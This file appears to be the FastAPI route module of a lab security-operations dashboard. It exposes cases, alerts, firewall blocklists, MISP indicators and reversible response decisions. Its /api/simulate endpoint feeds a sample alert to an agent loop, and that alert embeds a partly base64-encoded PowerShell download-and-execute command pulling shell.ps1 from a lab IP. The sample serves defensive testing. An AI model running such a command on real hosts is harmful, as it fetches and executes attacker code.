import os
import re
import copy
import json
import threading
from datetime import datetime
from typing import Optional
from fastapi import APIRouter, Body
from fastapi.responses import HTMLResponse
from web.state import STATE, save_persistent_state, format_vn_time
from core.finding_engine import ensure_case_findings
from tools.firewall_tools import clear_all_pfsense_blocks, tool_unblock_firewall_ip, sync_pfsense_blocklist
from core.misp_vault import get_ioc_records, add_ioc_record, fetch_open_misp_feeds
from core.case_manager import (
    _CASE_LOCK,
    _ensure_case_alert_ids_locked,
    close_expired_cases,
    ensure_all_case_alert_ids,
    get_case_by_id,
    update_case_status,
    update_case_note,
    build_and_save_case_graph,
    list_all_alerts,
    get_alert_by_id,
    update_alert_metadata,
    _enrich_alert_view,
)
from core.asset_manager import (
    get_assets_with_case_counts,
    upsert_asset,
    delete_asset,
)
from core.contingency_room import (
    get_contingency_rooms_overview,
    create_contingency_room,
    update_contingency_room,
    delete_contingency_room,
    attach_case_to_room,
    detach_case_from_room,
    post_room_message,
    create_and_execute_decision,
    propose_revert_decision,
    reject_revert_proposal,
    revert_tactical_decision,
    reapply_tactical_decision,
    reconcile_active_controls_locked,
)

router = APIRouter()

@router.get("/api/state")
def get_state():
    close_expired_cases()
    ensure_all_case_alert_ids()
    rooms_overview = get_contingency_rooms_overview()
    return {
        "stats": STATE["stats"],
        "endpoint_containment": STATE.get("endpoint_containment", {}),
        "agent_ip_registry": STATE.get("agent_ip_registry", {}),
        "cases": STATE.get("cases", []),
        "parent_incidents": STATE.get("parent_incidents", []),
        "assets": get_assets_with_case_counts(),
        "contingency_rooms": rooms_overview["rooms"],
        "tactical_decisions": rooms_overview["decisions"],
        "control_audit_logs": list(STATE.get("control_audit_logs", []))[:100],
        "guardrail_events": list(STATE.get("guardrail_events", []))[:100],
        "reasoning_stream": list(STATE["reasoning_stream"]),
        "decisions": list(STATE["decisions"])
    }


@router.get("/api/guardrails")
def get_guardrails(limit: int = 100):
    safe_limit = max(1, min(200, int(limit or 100)))
    return {
        "guardrail_blocks": int(STATE.get("stats", {}).get("guardrail_blocks", 0) or 0),
        "events": list(STATE.get("guardrail_events", []))[:safe_limit],
    }

@router.get("/api/cases")
def get_cases(domain: str = "", status: str = ""):
    close_expired_cases()
    ensure_all_case_alert_ids()
    cases = list(STATE.get("cases", []))
    if domain:
        d_up = domain.strip().upper()
        cases = [c for c in cases if c.get("domain") == d_up]
    if status:
        s_up = status.strip().upper()
        cases = [c for c in cases if c.get("status") == s_up]
    return {
        "cases": cases,
        "parent_incidents": STATE.get("parent_incidents", []),
        "agent_ip_registry": STATE.get("agent_ip_registry", {}),
    }

@router.post("/api/cases/{case_id}/status")
def set_case_status(case_id: str, payload: dict):
    new_status = payload.get("status", "")
    reason = payload.get("reason", "")
    ok, updated_case, msg = update_case_status(case_id, new_status, reason)
    return {"success": ok, "case": updated_case, "message": msg}


@router.patch("/api/cases/{case_id}/note")
@router.post("/api/cases/{case_id}/note")
def patch_case_note(case_id: str, payload: dict = Body(default={})):
    note = payload.get("note", "") if isinstance(payload, dict) else ""
    ok, updated_case, msg = update_case_note(case_id, note)
    return {"success": ok, "case": updated_case, "message": msg}


@router.get("/api/alerts")
def get_alerts(
    case_id: str = "",
    status: str = "",
    domain: str = "",
    min_level: int = 0,
    q: str = "",
):
    close_expired_cases()
    alerts = list_all_alerts(
        case_id=case_id,
        status=status,
        domain=domain,
        min_level=min_level,
        query=q,
    )
    return {"alerts": alerts, "total": len(alerts)}


@router.get("/api/alerts/{alert_id}")
def get_alert_detail(alert_id: str):
    close_expired_cases()
    case_obj, alert_obj = get_alert_by_id(alert_id)
    if not case_obj or not alert_obj:
        return {
            "success": False,
            "alert": None,
            "case": None,
            "message": f"Không tìm thấy Alert {alert_id}.",
        }
    return {
        "success": True,
        "alert": _enrich_alert_view(case_obj, alert_obj),
        "case": case_obj,
    }


@router.patch("/api/alerts/{alert_id}")
@router.post("/api/alerts/{alert_id}")
def patch_alert(alert_id: str, payload: dict = Body(default={})):
    body = payload if isinstance(payload, dict) else {}
    kwargs = {}
    if "note" in body:
        kwargs["note"] = body.get("note")
    if "tags" in body:
        kwargs["tags"] = body.get("tags")
    if "triage_status" in body:
        kwargs["triage_status"] = body.get("triage_status")
    ok, updated_alert, parent_case, msg = update_alert_metadata(alert_id, **kwargs)
    return {
        "success": ok,
        "alert": updated_alert,
        "case": parent_case,
        "message": msg,
    }

@router.get("/api/cases/{case_id}/findings")
def get_case_findings(case_id: str):
    close_expired_cases()
    clean_id = str(case_id or "").strip()
    with _CASE_LOCK:
        case_obj = get_case_by_id(clean_id)
        if not case_obj:
            return {
                "success": False,
                "case_id": clean_id,
                "findings": [],
                "pending_finding_queue": [],
                "total": 0,
                "message": f"Không tìm thấy Case {case_id}.",
            }
        _ensure_case_alert_ids_locked(case_obj)
        ensure_case_findings(case_obj, format_ts_fn=format_vn_time)
        case_id_val = case_obj.get("id", clean_id)
        findings = copy.deepcopy([f for f in (case_obj.get("findings") or []) if isinstance(f, dict)])
        pending_q = copy.deepcopy([q for q in (case_obj.get("pending_finding_queue") or []) if isinstance(q, dict)])
    return {
        "success": True,
        "case_id": case_id_val,
        "findings": findings,
        "pending_finding_queue": pending_q,
        "total": len(findings),
    }


@router.post("/api/cases/{case_id}/replay")
def replay_case(case_id: str, payload: Optional[dict] = Body(default=None)):
    from core.controller import try_start_case_replay
    body = payload if isinstance(payload, dict) else {}
    raw_fid = body.get("finding_id")
    finding_id = str(raw_fid).strip() or None if raw_fid is not None else None
    ok, busy, msg = try_start_case_replay(case_id, finding_id=finding_id)
    return {"success": ok, "busy": busy, "message": msg}


@router.post("/api/cases/{case_id}/findings/{finding_id}/replay")
def replay_case_finding(case_id: str, finding_id: str):
    from core.controller import try_start_case_replay
    clean_fid = str(finding_id or "").strip()
    if not clean_fid:
        return {"success": False, "busy": False, "message": "Thiếu finding_id hợp lệ để replay Finding."}
    ok, busy, msg = try_start_case_replay(case_id, finding_id=clean_fid)
    return {"success": ok, "busy": busy, "message": msg}

@router.get("/api/cases/{case_id}/graph")
def get_case_graph(case_id: str):
    case_obj = get_case_by_id(case_id)
    if not case_obj:
        return {"success": False, "graph": None, "message": f"Không tìm thấy Case {case_id}."}
    graph = case_obj.get("attack_graph")
    if not graph:
        return {"success": True, "graph": None, "message": "Case chưa có sơ đồ được vẽ."}
    return {"success": True, "graph": graph, "message": "Đã tải sơ đồ đã lưu."}

@router.post("/api/cases/{case_id}/graph")
def generate_case_graph(case_id: str):
    ok, graph_data, msg = build_and_save_case_graph(case_id)
    return {"success": ok, "graph": graph_data, "message": msg}

@router.get("/api/assets")
def list_assets():
    close_expired_cases()
    return {"assets": get_assets_with_case_counts()}

@router.post("/api/assets")
def save_asset(payload: dict):
    ok, asset, msg = upsert_asset(payload)
    return {
        "success": ok,
        "asset": asset,
        "message": msg,
        "assets": get_assets_with_case_counts(),
    }

@router.delete("/api/assets/{asset_id}")
def remove_asset(asset_id: str):
    ok, msg = delete_asset(asset_id)
    return {
        "success": ok,
        "message": msg,
        "assets": get_assets_with_case_counts(),
    }


@router.get("/api/rooms")
def list_contingency_rooms():
    close_expired_cases()
    return get_contingency_rooms_overview()


@router.post("/api/rooms")
def add_contingency_room(payload: dict):
    ok, room, msg = create_contingency_room(payload)
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "room": room,
        "message": msg,
        "rooms": overview["rooms"],
        "decisions": overview["decisions"],
    }


@router.patch("/api/rooms/{room_id}")
@router.post("/api/rooms/{room_id}/update")
def edit_contingency_room(room_id: str, payload: dict):
    ok, room, msg = update_contingency_room(room_id, payload)
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "room": room,
        "message": msg,
        "rooms": overview["rooms"],
    }


@router.delete("/api/rooms/{room_id}")
def remove_contingency_room(room_id: str):
    ok, msg = delete_contingency_room(room_id)
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "message": msg,
        "rooms": overview["rooms"],
        "decisions": overview["decisions"],
    }


@router.post("/api/rooms/{room_id}/cases")
def add_case_to_room(room_id: str, payload: dict):
    ok, room, msg = attach_case_to_room(room_id, payload.get("case_id", ""))
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "room": room,
        "message": msg,
        "rooms": overview["rooms"],
        "decisions": overview["decisions"],
    }


@router.delete("/api/rooms/{room_id}/cases/{case_id}")
def remove_case_from_room(room_id: str, case_id: str):
    ok, room, msg = detach_case_from_room(room_id, case_id)
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "room": room,
        "message": msg,
        "rooms": overview["rooms"],
        "decisions": overview["decisions"],
    }


@router.post("/api/rooms/{room_id}/messages")
def send_room_message(room_id: str, payload: dict):
    ok, room, msg = post_room_message(room_id, payload)
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "room": room,
        "message": msg,
        "rooms": overview["rooms"],
    }


@router.get("/api/decisions")
def list_decisions():
    close_expired_cases()
    overview = get_contingency_rooms_overview()
    return {
        "decisions": overview["decisions"],
        "audit_logs": list(STATE.get("control_audit_logs", []))[:100],
    }


@router.post("/api/decisions")
def execute_global_decision(payload: dict):
    room_id = str(payload.get("room_id") or "").strip() if isinstance(payload, dict) else ""
    ok, res_obj, msg = create_and_execute_decision(room_id, payload)
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "decision": res_obj.get("decision") if isinstance(res_obj, dict) else None,
        "room": res_obj.get("room") if isinstance(res_obj, dict) else None,
        "message": msg,
        "rooms": overview["rooms"],
        "decisions": overview["decisions"],
    }


@router.post("/api/rooms/{room_id}/decisions")
def execute_room_decision(room_id: str, payload: dict):
    ok, res_obj, msg = create_and_execute_decision(room_id, payload)
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "decision": res_obj.get("decision") if isinstance(res_obj, dict) else None,
        "room": res_obj.get("room") if isinstance(res_obj, dict) else None,
        "message": msg,
        "rooms": overview["rooms"],
        "decisions": overview["decisions"],
    }


@router.post("/api/decisions/{decision_id}/propose-revert")
def propose_revert(decision_id: str, payload: dict = Body(default={})):
    reason = payload.get("reason", "") if isinstance(payload, dict) else ""
    proposed_by = payload.get("proposed_by", "SOC Operator") if isinstance(payload, dict) else "SOC Operator"
    room_id = payload.get("room_id", "") if isinstance(payload, dict) else ""
    ok, res_obj, msg = propose_revert_decision(
        decision_id,
        reason=reason,
        proposed_by=proposed_by,
        room_id=room_id,
    )
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "decision": res_obj.get("decision") if isinstance(res_obj, dict) else None,
        "room": res_obj.get("room") if isinstance(res_obj, dict) else None,
        "message": msg,
        "rooms": overview["rooms"],
        "decisions": overview["decisions"],
    }


@router.post("/api/decisions/{decision_id}/reject-proposal")
def reject_revert(decision_id: str, payload: dict = Body(default={})):
    reason = payload.get("reason", "") if isinstance(payload, dict) else ""
    actor = payload.get("actor", "SOC Commander") if isinstance(payload, dict) else "SOC Commander"
    ok, res_obj, msg = reject_revert_proposal(decision_id, reason=reason, actor=actor)
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "decision": res_obj.get("decision") if isinstance(res_obj, dict) else None,
        "room": res_obj.get("room") if isinstance(res_obj, dict) else None,
        "message": msg,
        "rooms": overview["rooms"],
        "decisions": overview["decisions"],
    }


@router.post("/api/decisions/{decision_id}/revert")
def revert_decision(decision_id: str, payload: dict = Body(default={})):
    reason = payload.get("reason", "") if isinstance(payload, dict) else ""
    actor = payload.get("actor", "SOC Commander") if isinstance(payload, dict) else "SOC Commander"
    ok, res_obj, msg = revert_tactical_decision(decision_id, reason=reason, actor=actor)
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "decision": res_obj.get("decision") if isinstance(res_obj, dict) else None,
        "room": res_obj.get("room") if isinstance(res_obj, dict) else None,
        "message": msg,
        "rooms": overview["rooms"],
        "decisions": overview["decisions"],
    }


@router.post("/api/decisions/{decision_id}/reapply")
def reapply_decision(decision_id: str, payload: dict = Body(default={})):
    reason = payload.get("reason", "") if isinstance(payload, dict) else ""
    ok, res_obj, msg = reapply_tactical_decision(decision_id, reason=reason)
    overview = get_contingency_rooms_overview()
    return {
        "success": ok,
        "decision": res_obj.get("decision") if isinstance(res_obj, dict) else None,
        "room": res_obj.get("room") if isinstance(res_obj, dict) else None,
        "message": msg,
        "rooms": overview["rooms"],
        "decisions": overview["decisions"],
    }

@router.post("/api/simulate")
def simulate_attack():
    from core.controller import run_agent_loop
    sample = {
        "source": "pfSense Suricata NIDS",
        "level": 10,
        "title": "ET SCAN Nmap Scripting Engine & Remote Code Execution Attempt",
        "src_ip": "192.168.63.250",
        "dest_ip": "192.168.214.10",
        "agent_ip": "192.168.214.10",
        "victim_ip": "192.168.214.10",
        "primary_hash": "44d88612fea8a8f36de82e1278abb02f",
        "mitre": ["T1046 - Network Service Discovery", "T1059.001 - PowerShell"],
        "file_hashes": ["44d88612fea8a8f36de82e1278abb02f"],
        "encoded_payload": "cG93ZXJzaGVsbCAtZW5jIElFWCAoTmV3LU9iamVjdCBOZXQuV2ViQ2xpZW50KS5Eb3dubG9hZFN0cmluZygnhttp://192.168.63.250/shell.ps1')"
    }
    threading.Thread(target=run_agent_loop, args=(sample,), daemon=True).start()
    return {"status": "triggered"}

@router.post("/api/clear-blocklist")
def clear_blocklist():
    success, msg = clear_all_pfsense_blocks()
    with _CASE_LOCK:
        STATE["stats"]["endpoint_actions"] = []
        STATE["stats"]["guardrail_blocks"] = 0
        STATE["endpoint_containment"] = {}
        STATE["guardrail_events"] = []
        reconcile_active_controls_locked()
        save_persistent_state()
    return {"success": success, "message": msg}

@router.post("/api/pfsense/sync")
def sync_pfsense():
    success, blocked_ips = sync_pfsense_blocklist(quiet=False)
    return {
        "success": success,
        "blocked_ips": blocked_ips,
        "message": f"Đã đồng bộ {len(blocked_ips)} IP từ pfSense SOC_BLOCKLIST." if success else "Không thể kết nối tới pfSense API."
    }

@router.post("/api/unblock")
def unblock_ip(payload: dict):
    ip = payload.get("ip")
    if not ip:
        return {"success": False, "message": "Thieu IP"}
    msg = tool_unblock_firewall_ip(ip)
    return {"success": True, "message": msg}

@router.get("/api/misp")
def get_misp_iocs(limit: int = 100, offset: int = 0, search: str = ""):
    records, total = get_ioc_records(limit=limit, offset=offset, search=search)
    return {
        "total": total,
        "limit": limit,
        "offset": offset,
        "iocs": records
    }

@router.post("/api/misp")
def add_misp_ioc(payload: dict):
    val = payload.get("value")
    if not val:
        return {"success": False, "message": "Thiếu giá trị indicator (value)"}
    try:
        entry = add_ioc_record(
            indicator=str(val).strip(),
            ioc_type=payload.get("type", "ip"),
            threat_name=payload.get("comment", "Lab Custom IOC"),
            source="Lab Custom",
            confidence=payload.get("threat_level", "High")
        )
        return {"success": True, "message": f"Đã thêm IOC {entry['id']}", "entry": entry}
    except Exception as e:
        return {"success": False, "message": str(e)}

@router.post("/api/misp/sync")
def sync_misp_feeds():
    """Kích hoạt tải và đồng bộ các Threat Feed công khai miễn phí chuẩn MISP/OSINT"""
    try:
        stats = fetch_open_misp_feeds()
        return {
            "success": True,
            "message": f"Đã đồng bộ thành công! Hiện có {stats['total_in_db']} IOCs trong SQLite Vault.",
            "stats": stats
        }
    except Exception as e:
        return {"success": False, "message": f"Lỗi đồng bộ feed: {str(e)}"}

_WEB_DIR = os.path.dirname(os.path.abspath(__file__))
_STATIC_DIR = os.path.join(_WEB_DIR, "static")
_INDEX_HTML_PATH = os.path.join(_WEB_DIR, "templates", "index.html")
_STATIC_ASSET_RE = re.compile(r"""(src|href)=(["'])(/static/[^"'?]+)\2""")


def _render_index_html_with_asset_versions() -> str:
    """Inject file mtime cache-busters (`?v=<mtime>`) into `/static/*` tags in index.html."""
    with open(_INDEX_HTML_PATH, "r", encoding="utf-8") as f:
        html = f.read()

    def _replace_static_url(match: re.Match) -> str:
        attr, quote, url = match.group(1), match.group(2), match.group(3)
        rel_path = url[len("/static/"):].lstrip("/")
        full_path = os.path.normpath(os.path.join(_STATIC_DIR, rel_path))
        static_root = os.path.normpath(_STATIC_DIR)
        if full_path.startswith(static_root + os.sep) and os.path.isfile(full_path):
            ver = int(os.path.getmtime(full_path))
            return f"{attr}={quote}{url}?v={ver}{quote}"
        return match.group(0)

    return _STATIC_ASSET_RE.sub(_replace_static_url, html)


@router.get("/", response_class=HTMLResponse)
def get_ui():
    return HTMLResponse(
        content=_render_index_html_with_asset_versions(),
        headers={"Cache-Control": "no-store, no-cache, must-revalidate"},
    )
